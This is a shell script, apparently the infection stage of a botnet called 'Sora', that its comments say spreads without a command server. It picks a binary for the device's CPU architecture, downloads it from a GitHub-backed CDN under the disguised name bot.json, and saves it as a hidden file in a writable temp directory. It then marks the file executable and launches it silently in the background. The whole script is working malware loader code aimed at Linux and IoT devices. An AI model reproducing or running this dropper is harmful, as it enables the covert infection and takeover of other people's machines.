#!/bin/sh
# Sora GitHub-only installer. Fetches the per-arch bot directly from the public
# CDN repo (rawcdn.githack.com) so infection needs no C2 server. wget/curl
# follow redirects, so the raw.githack.com (301->https) fallback also works on
# https-capable busybox.
ARCH=$(uname -m 2>/dev/null)
case "$ARCH" in
    x86_64|amd64) A=x86_64 ;;
    i?86) A=i686 ;;
    aarch64|arm64) A=aarch64 ;;
    armv7*|armv8*) A=armv7l ;;
    armv6*) A=armv6l ;;
    armv5*) A=armv5l ;;
    mips64el|mipsel) A=mipsel ;;
    mips64|mips) A=mips ;;
    riscv64) A=riscv64 ;;
    *) A=x86_64 ;;
esac

BASE=http://rawcdn.githack.com/MedusaSH/sora-cdn/master/release
ALT=http://raw.githack.com/MedusaSH/sora-cdn/master/release
DIR=/tmp
[ -d /dev/shm ] && [ -w /dev/shm ] && DIR=/dev/shm
[ -d /var/tmp ] && [ -w /var/tmp ] && DIR=/var/tmp
OUT="$DIR/.sora_$A"

fetch() {
    command -v wget >/dev/null 2>&1 && wget -q -T 15 "$1" -O "$2" 2>/dev/null && [ -s "$2" ] && return 0
    command -v curl >/dev/null 2>&1 && curl -fsS -m 20 "$1" -o "$2" 2>/dev/null && [ -s "$2" ] && return 0
    command -v uclient-fetch >/dev/null 2>&1 && uclient-fetch -q -T 15 -O "$2" "$1" 2>/dev/null && [ -s "$2" ] && return 0
    return 1
}

for B in "$BASE" "$ALT"; do
    if fetch "$B/$A/bot.json" "$OUT"; then
        chmod +x "$OUT" 2>/dev/null
        nohup "$OUT" >/dev/null 2>&1 &
        exit 0
    fi
done
exit 1
